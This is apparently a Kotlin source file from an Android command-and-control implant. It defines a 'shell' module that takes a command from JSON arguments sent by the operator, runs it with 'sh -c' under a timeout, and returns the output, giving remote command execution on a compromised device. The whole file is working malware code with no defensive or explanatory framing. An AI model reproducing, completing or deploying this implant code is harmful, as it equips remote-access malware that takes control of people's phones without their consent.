package com.c2.implant.modules

import android.content.Context
import kotlinx.serialization.json.*
import java.io.BufferedReader
import java.io.InputStreamReader

class ShellModule : Module {
    override val name = "shell"

    override suspend fun execute(ctx: Context,
                                 args: JsonObject): JsonObject {
        val cmd = args["command"]?.jsonPrimitive?.content
            ?: return err("no_command")
        val timeout = args["timeout"]?.jsonPrimitive?.intOrNull ?: 30
        return try {
            val pb = ProcessBuilder("sh", "-c", cmd)
            pb.redirectErrorStream(true)
            val p = pb.start()
            val out = StringBuilder()
            val reader = BufferedReader(InputStreamReader(p.inputStream))
            val done = p.waitFor(timeout.toLong(),
                java.util.concurrent.TimeUnit.SECONDS)
            if (!done) p.destroyForcibly()
            var line: String?
            while (reader.readLine().also { line = it } != null) {
                out.append(line).append('\n')
                if (out.length > 262144) break
            }
            buildJsonObject {
                put("status", "ok")
                put("exit", p.exitValue())
                put("output", out.toString())
            }
        } catch (t: Throwable) {
            err("shell_failed:${t.message}")
        }
    }
    private fun err(m: String) = buildJsonObject {
        put("status", "error"); put("error", m)
    }
}
